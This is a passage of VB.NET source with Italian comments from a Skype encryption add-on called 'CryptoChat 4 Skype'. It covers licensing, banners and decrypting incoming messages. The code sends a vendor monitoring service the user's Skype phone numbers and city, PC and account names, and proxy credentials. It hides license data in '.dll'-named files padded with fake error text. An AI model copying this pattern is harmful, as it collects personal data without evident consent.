        SkypeUserCitta = userLogged.City

        ' TELEFONO (UFFICIO)
        SkypeUserTelefonoUfficio = userLogged.PhoneOffice

        ' TELEFONO (CASA) (IN CLIENTI FAX)
        SkypeUserTelefonoCasa = userLogged.PhoneHome

        ' CELLULARE 
        SkypeUserTelefonoCellulare = userLogged.PhoneMobile





        Dim n As Integer
        Dim s As String

        Dim FDatoSERVER(6) As String


        Dim FileServerLICENZA_criptato As New FileInfo(PathApplication & _
            "\" & FileServerLICENZA)

        ' se il file esiste ...lo legge e lo aggiorna
        If FileServerLICENZA_criptato.Exists Then



            Try


                ' apre il file licenza sul SERVER decriptandolo 
                'per controllare le licenze assegnate....
                '*********************************************************************

                '**************************************************************
                ' BLOCCO CHE DECRIPTA STRINGA DA FILE
                '**************************************************************
                ' decripta il file e lo mette in stringa
                s$ = objLFCrypto.DecryptFile(PathApplication & _
                "\" & FileServerLICENZA, _
                "<REMOVED: historic code>")

                ' toglie il chr(10) 
                s$ = Replace(s$, Chr(10), "")

                ' spalma il contenuto della stringa in matrice stringhe
                FDatoSERVER = s$.Split(Chr(13))




                ' LICENZE ACQUISTATE
                '******************************
                ' mette nella variabile del ws il dato delle lic
                LicenzeAcquistate = CInt(FDatoSERVER(4))



                'Me.Visible = False


                Me.Focus()
                'Me.Refresh()







                ' RAGIONE SOCIALE
                '******************************
                ' la var ws della ragione sociale

                ' SE E' NULLA 
                If FDatoSERVER(5) = "" Then

                    FDatoSERVER(5) = SkypeUserLogged
                    RagioneSociale = SkypeUserLogged

                Else

                    RagioneSociale = FDatoSERVER(5)

                End If



                ' DATA INSTALLAZIONE
                '*********************************
                ' VALUTA SE NON E' VUOTA NEL FILE LA DATAINSTALL...SE NO SIAMO A PRIMO AVVIO
                ' PER CUI LA CREA....NOW
                If FDatoSERVER(6) = "" Then

                    FDatoSERVER(6) = Now
                    DataInstall = CDate(FDatoSERVER(6))

                Else

                    DataInstall = CDate(FDatoSERVER(6))

                End If



                ' cancella il file licenza SERVER
                Kill(PathApplication & "\" & FileServerLICENZA)


                'e riscrive il file licenza SERVER criptato (è cambiato solo la data
                ' di installl.....)

                '**************************************************************
                ' BLOCCO CHE CRIPTA STRINGA IN FILE
                '**************************************************************
                Dim msg As String
                Dim strModificata As String

                For n% = 0 To FDatoSERVER.Length - 1
                    strModificata = strModificata & FDatoSERVER(n%) & Chr(13) & Chr(10)
                Next n%

                ' cripta il file e lo salva su disco
                msg = objLFCrypto.EncryptFile(strModificata, PathApplication & _
                "\" & FileServerLICENZA, _
                "<REMOVED: historic code>")

                If msg <> "OK" Then
                    MsgBox(msg)
                End If





            Catch ex As Exception



                'If ex.Message = "Skype Application Interface Not Available" Then

                '    MsgBox("I not find Skype (TM)...download and install it from http://www.skype.com !", MsgBoxStyle.Critical)

                'Else

                '    MsgBox(ex.ToString, MsgBoxStyle.Critical)

                'End If


                'End



            End Try




            ' se NON ESISTE (primo avvio) lo crea run time
        Else

            Try


                ' LICENZE ACQUISTATE
                '******************************
                ' default
                LicenzeAcquistate = "1"
                FDatoSERVER(4) = LicenzeAcquistate




                'Me.Visible = False


                Me.Focus()
                Me.Refresh()



                ' RAGIONE SOCIALE
                '******************************
                ' la var ws della ragione sociale
                '**********************************
                ' mette il valore dell'handle skype in ragione sociale
                FDatoSERVER(5) = SkypeUserLogged
                RagioneSociale = SkypeUserLogged



                ' DATA INSTALLAZIONE (NOW)
                '*********************************
                FDatoSERVER(6) = Now
                DataInstall = CDate(FDatoSERVER(6))


                'e crea a RUNTIME  il file licenza SERVER criptato 

                '**************************************************************
                ' BLOCCO CHE CRIPTA STRINGA IN FILE
                '**************************************************************
                Dim msg As String
                Dim strModificata As String

                For n% = 0 To FDatoSERVER.Length - 1
                    strModificata = strModificata & FDatoSERVER(n%) & Chr(13) & Chr(10)
                Next n%

                ' cripta il file e lo salva su disco
                msg = objLFCrypto.EncryptFile(strModificata, PathApplication & _
                "\" & FileServerLICENZA, _
                "<REMOVED: historic code>")

                If msg <> "OK" Then
                    MsgBox(msg)
                End If




            Catch ex As Exception


                'If ex.Message = "Skype Application Interface Not Available" Then

                '    MsgBox("I not find Skype (TM)...download and install it from http://www.skype.com !", MsgBoxStyle.Critical)

                'Else

                '    MsgBox(ex.ToString, MsgBoxStyle.Critical)

                'End If


                'End


            End Try


        End If



    End Sub

    Public Sub LanciaLFSoftwareMonitorWS()

        ' se non c'è connessione....o il ws è giù.....prosegue.....
        Try


            Dim LFSM As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti



            ' LANCIA DLL ATTACCATA A WEB SERVICE CON TUTTI I DATI E RICEVE la KEY SE OCCORRE.....
            Chiave = LFSM.TrasmettiDati( _
            "<REMOVED: historic code>", _
            NuovaAttivazione, _
            ChiaveRemota, _
            NomeSoftware, _
            NomePC, _
            Stato, _
            DataWS, _
            NomeUtenteSO, _
            TipoSO, _
            DomainSO, _
            LicenzeAcquistate, _
            RagioneSociale, _
            DataInstall, _
            SkypeUserNazione, _
            SkypeUserStatoGeografico, _
            SkypeUserCitta, _
            SkypeUserTelefonoUfficio, _
            SkypeUserTelefonoCasa, _
            SkypeUserTelefonoCellulare, _
            SkypeUserLoggedHandle, _
            SkypeUserLogged, _
            My.Application.Info.Version.ToString, _
            ProxyAbilitato, _
            ProxyUser, _
            ProxyPassword, _
            ProxyDominio, _
            ProxyHost, _
            ProxyPorta)



            Dim ID As String

            ' CREA VAR LOCALE PER EVITARE CHE LA CHIAVE
            ' VENGA LANCIATA DA QUALCHE ALTRA PARTE E CANCELLI
            ' POI LA SCRITTA IN CIMA DELL'ID
            ID = Chiave

            ' setta il testo della finestra con la versione corrente
            Me.Text = "CryptoChat 4 Skype " & My.Application.Info.Version.ToString & _
            " (x86 - x64) - Asymmetric Cryptography 1024 bits - ID: " & ID



            ' è riuscito a comunicare i dati e setta a true la relativa variabile
            ' che non fa + collegarsi al web service
            HoComunicatoDati = True


            NuovaAttivazione = False


            ' se sono alla prima installazione , per cui Key <> ""...
            If Chiave <> "" Then

                ' scrivo il numero Key che mi ha dato il WS , nel file 
                '<ApplicationName>.002.dll nella dir Win/Sys32 (in chiaro) e
                '<ApplicationName>.002.dll nella dir PathApplication (criptato)
                Call ScriveSeriale()

            Else

                '***********************************
                ' ATTENZIONE PERICOLO : DA REMMARE DOPO LE PROVE
                ' **************************************
                ' SINCRONIZZAZIONE DEI FILES <ApplicationName>.002.dll
                '***************************************************
                ' scrive nel file <ApplicationName>.002.dll nella dir 
                'PathApplication(criptato), il valore preso dal file 
                '<ApplicationName>.002.dll nella dir Win/Sys32 (in chiaro)
                '(variabile KeyRemoto) ...questo per poter sincronizzare i 2
                ' files <ApplicationName>.002.dll ... se cambio quello in chiaro
                ' mi cambia anche quello criptato ....

                ' VOCE DA REMMARE ....
                'Call ScriveSerialeAggiornandoFiles_extName()



            End If








            ' QUI AGGIORNA IL NUMERO DI SOFTWARE Crypto CHAT ON LINE
            '****************************************************

            ' numero prima di scritta
            'strUsersOnLine = Format(CInt(LFSM.RestituisceNumeroSoftwarePerNomeSoftwareEPerStato("<REMOVED: historic code>", "LFCryptoChat4Skype", "ON")), "#,##0;(#,##0)") & " Skype Crypto Chat Users OnLine"


            ' scritta prima di numero
            strUsersOnLine = _
            Format(CInt(LFSM.RestituisceNumeroSoftwarePerNomeSoftwareEPerStato("<REMOVED: historic code>", "LFCryptoChat4Skype", "ON", _
            ProxyAbilitato, _
            ProxyUser, _
            ProxyPassword, _
            ProxyDominio, _
            ProxyHost, _
            ProxyPorta)), "#,##0;(#,##0)")


            ' utente loggato in basso a sx
            strUserLogged = "Skype User Logged In: " & SkypeUserLogged



            'MsgBox("strUsersOnLine=" & strUsersOnLine)

            If strUsersOnLine = "0" Then

                strUsersOnLine = " CryptoChat 4 Skype Users OnLine: N/D"

            Else
                strUsersOnLine = " CryptoChat 4 Skype Users OnLine: " & strUsersOnLine
            End If



        Catch

            ' proseguiamo....



            ' scritta prima di numero
            strUsersOnLine = " CryptoChat 4 Skype Users OnLine: N/D"

            ' utente loggato in basso a sx
            strUserLogged = "Skype User Logged In: N/D" '& SkypeUserLogged


            ' setta il testo della finestra con la versione corrente
            Me.Text = "CryptoChat 4 Skype " & My.Application.Info.Version.ToString & _
            " (x86 - x64) - Asymmetric Cryptography 1024 bits - ID: N/D"



        End Try


    End Sub

    Public Sub ScriveSeriale()

        ' QUESTO NON SERVE ..... (ANDAVA BENE PER IL SERVER)
        '*************************************************
        ' scrive il file seriale al momento dell'attivazione nella sys32 del SERVER
        'FileOpen(1, DirWin & "\" & ApplicationName & ".002.dll", OpenMode.Append)
        'PrintLine(1, Key)
        'FileClose(1)


        'scrive lo stesso file (criptato) anche nella PathApplication (serve poi
        ' per l'attivazione via Internet)...lo scrive solo 1volta al momento della
        ' prima attivazione.....
        Call ScriveSerialeInPathApplication()



    End Sub

    Public Sub ScriveSerialeInPathApplication()


        Dim n As Integer
        Dim s As String

        Dim FDatoSERVER(6) As String


        ' ricava il path dell'exe
        'PathApplication = Microsoft.VisualBasic.Left(Application.ExecutablePath, Len(Application.ExecutablePath) - (Len(ApplicationName) + 4))
        PathApplication = My.Computer.FileSystem.SpecialDirectories.MyDocuments & _
                          "\My Crypto Chat 4 Skype "




        ' scrive il file SERVER AZZERATO
        '*****************************************
        FDatoSERVER(0) = "Cripted by Luca Formica SOFTANDARTS GENOVA"
        FDatoSERVER(1) = "Questo è trash...Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:"
        FDatoSERVER(2) = Chiave
        FDatoSERVER(3) = "Altro trash...13 Oct 2002 17:47:24 +0200: Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 17:48:57 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:48:57 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 22:10:10 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso."
        FDatoSERVER(4) = ""
        FDatoSERVER(5) = ""
        FDatoSERVER(6) = ""


        Try
            ' non ha dato errore per cui....cancella il file licenza SERVER
            Kill(PathApplication & "\" & ApplicationName & ".002.dll")

        Catch

        End Try


        'e riscrive il file licenza SERVER criptato

        '**************************************************************
        ' BLOCCO CHE CRIPTA STRINGA IN FILE
        '**************************************************************
        Dim msg As String
        Dim strModificata As String

        For n% = 0 To FDatoSERVER.Length - 1
            strModificata = strModificata & FDatoSERVER(n%) & Chr(13) & Chr(10)
        Next n%

        ' cripta il file e lo salva su disco
        msg = objLFCrypto.EncryptFile(strModificata, PathApplication & _
        "\" & ApplicationName & ".002.dll", _
        "<REMOVED: historic code>")

        If msg <> "OK" Then
            MsgBox(msg)
        End If




    End Sub

    Public Sub LeggeScriveSerialeCodiceSMS()


        ' ricava il path dell'exe
        'PathApplication = Microsoft.VisualBasic.Left(Application.ExecutablePath, Len(Application.ExecutablePath) - (Len(ApplicationName) + 4))


        Dim FileLicenzaLocale As New FileInfo(PathApplication & "\" & FileCodiceSerialeClient)


        Dim n As Integer
        Dim s As String
        Dim FDato(3) As String



        ' se il file della licenza locale esiste 
        If FileLicenzaLocale.Exists Then


            ' legge il file licenza locale decriptandolo

            '**************************************************************
            ' BLOCCO CHE DECRIPTA STRINGA DA FILE
            '**************************************************************
            ' decripta il file e lo mette in stringa
            s$ = objLFCrypto.DecryptFile(PathApplication & _
            "\" & FileCodiceSerialeClient, _
            "<REMOVED: historic code>")

            ' toglie il chr(10)
            s$ = Replace(s$, Chr(10), "")

            ' spalma il contenuto della stringa in matrice stringhe
            FDato = s$.Split(Chr(13))



            ' mette nella var globale
            CodiceSerialeSMS = FDato(2)


            ' se non esiste il file licenza locale....lo crea
        Else



            ' scrive il file codice seriale sms criptato
            '*****************************************
            FDato(0) = "Cripted by Luca Formica SOFTANDARTS GENOVA"
            FDato(1) = "Questo è trash...Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:"
            FDato(2) = "XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXX"
            FDato(3) = "Altro trash...13 Oct 2002 17:47:24 +0200: Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 17:48:57 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:48:57 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 22:10:10 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso."




            '**************************************************************
            ' BLOCCO CHE CRIPTA STRINGA IN FILE
            '**************************************************************
            Dim msg As String
            Dim strModificata As String

            For n% = 0 To FDato.Length - 1
                strModificata = strModificata & FDato(n%) & Chr(13) & Chr(10)
            Next n%

            ' cripta il file e lo salva su disco
            msg = objLFCrypto.EncryptFile(strModificata, PathApplication & _
            "\" & FileCodiceSerialeClient, _
            "<REMOVED: historic code>")

            If msg <> "OK" Then
                MsgBox(msg)
            End If

 
 

        End If




    End Sub




    Private Sub TimerEntrata_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerEntrata.Elapsed


        ' incrementa l'opacita
        Opacita = Opacita + 0.05

        ' setta l'opacita
        Me.Opacity = Opacita

        ' se siamo arrivati al 100% ferma il timer
        If Me.Opacity = 1.0 Then


            TimerEntrata.Stop()


        Else

            TimerEntrata.Start()

        End If



    End Sub





    Private Sub TimerUscita_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerUscita.Elapsed



        ' decrementa l'opacita
        Opacita = Opacita - 0.05

        ' setta l'opacita
        Me.Opacity = Opacita


        ' se siamo arrivati a 0 ferma il timer
        If Me.Opacity = 0.0 Then


            TimerUscita.Stop()

            ' nascondo la finestra
            Me.Visible = False

            ' sceglie RANDOM e aggiorna banner
            ' su finestra a icona (così non rallenta nulla!)
            SceglieRandomAggiornaBanner()


            ' qui il codice che aggiorna i contatti in linea tramite
            ' webservices...(così non rallenta nulla!)
            TimerRefreshBanner.Start()


            ' parte il timer che controlla la versione: se c'è mette var bool
            ' a true e non controlla più
            TimerCheckVersion.Start()


        Else

            TimerUscita.Start()

        End If


    End Sub

    Private Sub BWLoginWebServices_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWLoginWebServices.DoWork





        ' 1)
        '*****
        Try


            ' recupera subito il nome del PC per poter lanciare
            ' la LeggiDatiDaFileControlloNOMEPC
            NomePC = System.Environment.MachineName.ToString


            ' per prima cosa controlla se il nome pc è cambiato:
            ' se è cambiato vuol dire che utente ha passato la dir di sistema
            ' del programma a qualcuno, per cui cancella i vecchi files di
            ' installazione e li ricrea nuovi
            Call LeggiDatiDaFileControlloNOMEPC()


            ' sub che controlla se è una nuova attivazione
            Call CercaSeriale()


            'lancia la sub che crea i files con i dati del cliente e li spara
            'al web server dei software
            Call CreaFilesCriptatiELanciaWebServiceLFSoftwareMonitor()



            ' FERMA bw del lampeggio del link del riavvio
            BWLampeggioLinkRiavvio.CancelAsync()
            BWLampeggioLinkRiavvio.Dispose()


            ' ABILITA IL CONTROLBOX (CON MINIMIZED E LA X)
            '**********************************************
            Me.ControlBox = True


            ' scritta prima di numero
            tsslUsersOnLine.Text = strUsersOnLine


            ' se non sono loggato non aggiorno utente
            If AxSkypeContactList1.ConnectionStatus = True Then

                ' utente loggato in basso a sx
                tssUserLogged.Text = strUserLogged


            End If



            ' QUI METTIAMO IL CODICE CHE SI COLLEGA (SE IL SERVER FUNZIONA)
            ' E CONTROLLA SE IL SOFTWARE DEVE FAR VEDERE I BANNER OPPURE NO
            '**************************************************************
            If IsWebAccessible() = True Then

                Try

                    ' CONVERTE LA STRINGA IN INTERO
                    IDSoftware = CInt(Chiave)

                    Dim LFSM As New _
                    LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti

                    ' SETTA IL VALORE PER VISUALIZZARE I BANNER
                    ' DA WEBSERVICE REMOTO
                    '*******************************************
                    BannerAbilitati = LFSM.RestituisceSeBannerAbilitatoInLicenzaPrimaria( _
                    "<REMOVED: historic code>", _
                    IDSoftware, _
                    ProxyAbilitato, _
                    ProxyUser, _
                    ProxyPassword, _
                    ProxyDominio, _
                    ProxyHost, _
                    ProxyPorta)




                Catch ex As Exception

                    ' SE DA ERRORE PERCHE LA CHIAVE è NULLA , METTE
                    ' A TRUE LA VAR PER VISUALIZZARE I BANNER (BannerAbilitati)
                    ' E VA AVANTI ....
                    BannerAbilitati = "TRUE"


                End Try

                



                ' SE IL SERVER NON E' ACCESSIBILE, 
            Else

                ' TANTO NON C'è CONNESSIONE...VEDIAMO BANNER LOCALE
                BannerAbilitati = "FALSE"


            End If

            


            ' se qui da errore vuol dire che o non c'è connessione internet

        Catch ex As Exception


            'MsgBox("1")

            Try



                ' sub che controlla se è una nuova attivazione
                Call CercaSeriale()


                ' lancia la sub che crea i files con i dati del cliente e li spara
                ' al web server dei software
                Call CreaFilesCriptatiELanciaWebServiceLFSoftwareMonitor()



                ' scritta prima di numero
                tsslUsersOnLine.Text = strUsersOnLine


                ' se non sono loggato non aggiorno utente
                If AxSkypeContactList1.ConnectionStatus = True Then

                    ' utente loggato in basso a sx
                    tssUserLogged.Text = strUserLogged


                End If



                ' setta il testo della finestra con la versione corrente
                Me.Text = "CryptoChat 4 Skype " & My.Application.Info.Version.ToString & _
                " (x86 - x64) - Asymmetric Cryptography 1024 bits - ID: (N/D)"
                


                ' FERMA bw del lampeggio del link del riavvio
                BWLampeggioLinkRiavvio.CancelAsync()
                BWLampeggioLinkRiavvio.Dispose()


                ' ABILITA IL CONTROLBOX (CON MINIMIZED E LA X)
                '**********************************************
                Me.ControlBox = True


                ' QUI METTIAMO IL CODICE CHE SI COLLEGA (SE IL SERVER FUNZIONA)
                ' E CONTROLLA SE IL SOFTWARE DEVE FAR VEDERE I BANNER OPPURE NO
                '**************************************************************
                If IsWebAccessible() = True Then

                    Try

                        ' CONVERTE LA STRINGA IN INTERO
                        IDSoftware = CInt(Chiave)

                        Dim LFSM As New _
                        LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti

                        ' SETTA IL VALORE PER VISUALIZZARE I BANNER
                        ' DA WEBSERVICE REMOTO
                        '*******************************************
                        BannerAbilitati = LFSM.RestituisceSeBannerAbilitatoInLicenzaPrimaria( _
                        "<REMOVED: historic code>", _
                        IDSoftware, _
                        ProxyAbilitato, _
                        ProxyUser, _
                        ProxyPassword, _
                        ProxyDominio, _
                        ProxyHost, _
                        ProxyPorta)



                    Catch ex1 As Exception

                        ' SE DA ERRORE PERCHE LA CHIAVE è NULLA , METTE
                        ' A TRUE LA VAR PER VISUALIZZARE I BANNER (BannerAbilitati)
                        ' E VA AVANTI ....
                        BannerAbilitati = "TRUE"


                    End Try





                    ' SE IL SERVER NON E' ACCESSIBILE, 
                Else

                    ' TANTO NON C'è CONNESSIONE...VEDIAMO BANNER LOCALE
                    BannerAbilitati = "FALSE"


                End If




                ' se da errore riparte il timer e fa tutto di nuovo ...
            Catch ex2 As Exception

                'MsgBox("2")


                ' scritta prima di numero
                tsslUsersOnLine.Text = strUsersOnLine


                ' se non sono loggato non aggiorno utente
                If AxSkypeContactList1.ConnectionStatus = True Then

                    ' utente loggato in basso a sx
                    tssUserLogged.Text = strUserLogged


                End If


                ' SE DA ANCORA ERRORE METTE
                ' A TRUE LA VAR PER VISUALIZZARE I BANNER (BannerAbilitati)
                ' E VA AVANTI ....
                BannerAbilitati = "TRUE"


            End Try



        End Try



        



    End Sub

    Private Sub BWEsce_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWEsce.DoWork


        Try




            Call Esce()


            ' blocca tutti i task separati
            BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
            BWAggiornaBanner.CancelAsync()
            BWCopiaServerNuoveChiavi.CancelAsync()





            m_skype = Nothing
            userLogged = Nothing

            AxSkypeContactList1.Dispose()

            Application.ExitThread()


            End

        Catch ex As Exception


            ' blocca tutti i task separati
            BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
            BWAggiornaBanner.CancelAsync()
            BWCopiaServerNuoveChiavi.CancelAsync()



            m_skype = Nothing
            userLogged = Nothing

            AxSkypeContactList1.Dispose()

            Application.ExitThread()

            End

        End Try





    End Sub


    Private Sub TimerFlashWindow_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerFlashWindow.Elapsed


        Success = FlashWindow(Me.Handle, 0)


    End Sub

    Private Sub frmMain_GotFocus(ByVal sender As Object, ByVal e As System.EventArgs) Handles Me.GotFocus


        ' quando riceve il focus spmette di lampeggiare
        TimerFlashWindow.Enabled = False
        TimerFlashWindow.Stop()


       





    End Sub



    Private Sub TimerRefreshBanner_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerRefreshBanner.Elapsed


        'MsgBox("TimerRefreshBanner")




        Try



            ' sceglie RANDOM e aggiorna banner
            'SceglieRandomAggiornaBanner()

            BWAggiornaBanner.RunWorkerAsync()


        Catch ex As Exception

        End Try






    End Sub


    Private Sub BackgroundWorkerAggiornaUsersOnLine_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BackgroundWorkerAggiornaUsersOnLine.DoWork




        Try



            '*******************************************************************
            ' QUI AGGIORNA IL NUMERO DI SOFTWARE Crypto CHAT ON LINE
            '****************************************************

            Dim LFSM As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti
            Dim i As Integer = 1
            Dim SkypeCryptoChatUsersOnLine As String


            '' funzione che controlla se il valore di IE nel registro
            '' è cambiato: serve se ad ex un utente prima è sotto rete
            '' con proxy e poi va a casa con portatile dove non ce l'ha:
            '' il programma così riprende a funzionare in automatico
            ''********************************************
            'ProxyAbilitato = ControllaProxyAbilitato()


            ' prova 1 volte a collegarsi al ws tramite la ddl relativa per
            ' recuperare il numero di utenti loggati....
            For i = 1 To 1

                SkypeCryptoChatUsersOnLine = _
                Format(CInt(LFSM.RestituisceNumeroSoftwarePerNomeSoftwareEPerStato("<REMOVED: historic code>", "LFCryptoChat4Skype", "ON", _
                ProxyAbilitato, _
                ProxyUser, _
                ProxyPassword, _
                ProxyDominio, _
                ProxyHost, _
                ProxyPorta)), "#,##0;(#,##0)")

                ' numero prima di scritta
                'tsslUsersOnLine.Text = SkypeCryptoChatUsersOnLine & " Skype Crypto Chat Users OnLine"

                ' scritta prima di numero
                tsslUsersOnLine.Text = "CryptoChat 4 Skype Users OnLine: " & SkypeCryptoChatUsersOnLine



                'MsgBox("SkypeCryptoChatUsersOnLine=" & SkypeCryptoChatUsersOnLine)

                If SkypeCryptoChatUsersOnLine <> "0" Then

                    Exit For

                Else

                    tsslUsersOnLine.Text = "CryptoChat 4 Skype Users OnLine: N/D"

                End If

            Next




            ' utente loggato in basso a sx
            tssUserLogged.Text = "Skype User Logged In: " & SkypeUserLogged


            ' portiamo focus a chat
            'txtSendMessage.Focus()


            'MsgBox(SkypeUserSelected)



            ' solo se la chiave è NULLA ....
            If Chiave = "" Then

                ' lancia questa sub che legge in locale ID
                ' e fa il refresh della scritta in cima alla frmMain
                '**************************************************
                CercaSerialePerRefreshTextFinestra()


            End If
            


            ' solo se la chiave  E' NULLA ....
            ' RICONTROLLA SE DEVO VISUALIZZARE I BANNER
            ' (VUOL DIRE CHE NON SONO RIUSCITO A PRENDERE LA
            ' CHIAVE
            If Chiave = "" Then


                ' QUI METTIAMO IL CODICE CHE SI COLLEGA (SE IL SERVER FUNZIONA)
                ' E CONTROLLA SE IL SOFTWARE DEVE FAR VEDERE I BANNER OPPURE NO
                '**************************************************************
                If IsWebAccessible() = True Then

                    Try

                        ' IDSOFTWARE L'HO RECUPERATO IN LOCALE
                        ' QUI SOPRA (CercaSerialePerRefreshTextFinestra)
                        '..........


                        ' SETTA IL VALORE PER VISUALIZZARE I BANNER
                        ' DA WEBSERVICE REMOTO
                        '*******************************************
                        BannerAbilitati = LFSM.RestituisceSeBannerAbilitatoInLicenzaPrimaria( _
                        "<REMOVED: historic code>", _
                        IDSoftware, _
                        ProxyAbilitato, _
                        ProxyUser, _
                        ProxyPassword, _
                        ProxyDominio, _
                        ProxyHost, _
                        ProxyPorta)



                    Catch ex1 As Exception

                        ' SE DA ERRORE  METTE
                        ' COMUNQUE A TRUE LA VAR PER VISUALIZZARE I BANNER (BannerAbilitati)
                        ' E VA AVANTI ....
                        BannerAbilitati = "TRUE"


                    End Try



                    ' SE IL SERVER NON E' ACCESSIBILE, 
                Else

                    ' TANTO NON C'è CONNESSIONE...VEDIAMO BANNER LOCALE
                    BannerAbilitati = "FALSE"


                End If


            End If
            



            ' se da errore non c'è + connessione internet
        Catch ex As Exception


            tsslUsersOnLine.Text = "CryptoChat 4 Skype Users OnLine: N/D"

            'MsgBox(ex.ToString)

            ' MsgBox("For use Skype Crypto Chat , loggin Skype !", MsgBoxStyle.Information)



        End Try



    End Sub


    Private Sub TimerRefreshUsersOnLine_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerRefreshUsersOnLine.Elapsed


        Try


            'MsgBox("TimerRefreshUsersOnLine")



            ' lancia il task che aggiorna gli users on line
            BackgroundWorkerAggiornaUsersOnLine.RunWorkerAsync()


            ' riavvia il timer
            TimerRefreshUsersOnLine.Start()



        Catch ex As Exception


            ' riavvia il timer
            TimerRefreshUsersOnLine.Start()


        End Try


        


    End Sub

    Private Sub m_skype_AttachmentStatus(ByVal Status As SKYPE4COMLib.TAttachmentStatus) Handles m_skype.AttachmentStatus

        'MsgBox(">Attachment status " & m_skype.Convert.AttachmentStatusToText(Status))
        If Status = cAttachmentStatus_Available Then m_skype.Attach()



    End Sub

    Private Sub m_skype_MessageStatus(ByVal pMessage As SKYPE4COMLib.ChatMessage, ByVal Status As SKYPE4COMLib.TChatMessageStatus) Handles m_skype.MessageStatus


        'MsgBox(">Message " & pMessage.Id & " status " & m_skype.Convert.ChatMessageStatusToText(Status))

        'cAttachmentStatus_Available = m_skype.Convert.TextToAttachmentStatus("AVAILABLE")
        'cMessageStatus_Sending = m_skype.Convert.TextToChatMessageStatus("SENDING")
        'cMessageStatus_Received = m_skype.Convert.TextToChatMessageStatus("RECEIVED")
        'cMessageType_Said = m_skype.Convert.TextToChatMessageType("SAID")
        'cMessageType_Left = m_skype.Convert.TextToChatMessageType("LEFT")


        If Status = cMessageStatus_Received Then



            '' QUI DEVE FAR PARTIRE IL BW CHE CONTROLLA CON WS
            '' SUL SERVER SE ESISTE UN COMANDO "ON": SE ESISTE
            '' LO LANCIA , SE NO ESCE
            '' NB: STESSA COSA DEVE FARLA SULL'AVVIO
            ''**************************************************

            '' SE IL BW E' BUSY = FALSE (QUINDI NON ATTIVO)
            ''***********************************************
            'If BWComandiRemoti.IsBusy = False Then


            '    ' AVVIA IL BW
            '    '**************
            '    BWComandiRemoti.RunWorkerAsync()


            'End If




DecriptaMessaggio:


            Try


                Dim strSkypeChatMessageBody, strSkypeChatMessageBodyFinal, strEncMessageTMP, strbyteEncMessage As String
                Dim n, m, h As Integer


                ' LA PRIMA COSA CHE FA E' DI VEDERE SE IL MESSAGGIO E' STATO
                ' INVIATO DA UN ALTRO SKYPE CRYPTO CHAT:
                '(QUESTO PER RIDURRE IL TRAFFICO CON LE CHAT NON CRIPTATE)
                '********************************************************
                Dim strMessaggioCriptato As String = _
                Trim(Microsoft.VisualBasic.Left(pMessage.Body, 38))


                ' QUI STESSA COSA CON NUOVO DOMINIO WWW.CRYPTOCHAT4.COM
                '*******************************************************
                Dim strMessaggioCriptato1 As String = _
                Trim(Microsoft.VisualBasic.Left(pMessage.Body, 39))



                ' SE IL MESSAGGIO NON è CRIPTATO ESCE DALLA SUB E NON
                ' DA ERRORE ....
                If (strMessaggioCriptato <> "Message Crypted with Skype Crypto Chat") Then



                    If (strMessaggioCriptato1 = "Message Crypted with CryptoChat 4 Skype") Then

                        ' va avanti
                        'MsgBox("vado avanti nuovo")

                    Else


                        'cursore default
                        Me.Cursor = System.Windows.Forms.Cursors.Default

                        'MsgBox(strMessaggioCriptato1)

                        'MsgBox("ho scritto sulla chat normaleeeee")

                        ' <REMOVED: commented-out test code>

                        Exit Sub



                    End If



                    ' messaggio che potrebbe essere cryptato con nuovo dominio
                Else

                    'MsgBox("il messagio potrebbe essere cryptato")

                    If (strMessaggioCriptato = "Message Crypted with Skype Crypto Chat") Then

                        ' va avanti
                        'MsgBox("vado avanti vecchio")

                    Else

                        'MsgBox(strMessaggioCriptato1)

                        If (strMessaggioCriptato1 = "Message Crypted with CryptoChat 4 Skype") Then


                            ' va avanti
                            'MsgBox("vado avanti nuovo!")

                        Else

                            'MsgBox("il messagio non è cryptato e ho scritto chat normale")

                            'cursore default
                            Me.Cursor = System.Windows.Forms.Cursors.Default

                            Exit Sub

                        End If

                    End If


                End If



                'MsgBox("il messagio è cryptato")





                ' SE IL MESSAGGIO E' CRIPTATO VA AVANTI....
                '******************************************



                '' VERSIONE CON LF DAVANTI A SKYPE CRYPTO CHAT
                ''*********************************************
                '' NB: TOGLIE I PRIMI 109 CARATTERI A SX DAL MESSAGGIO SKYPE 
                '' (ELIMINA LO SPOT CHE COMUNICA AD UTENTE DOVE SCARICARE IL
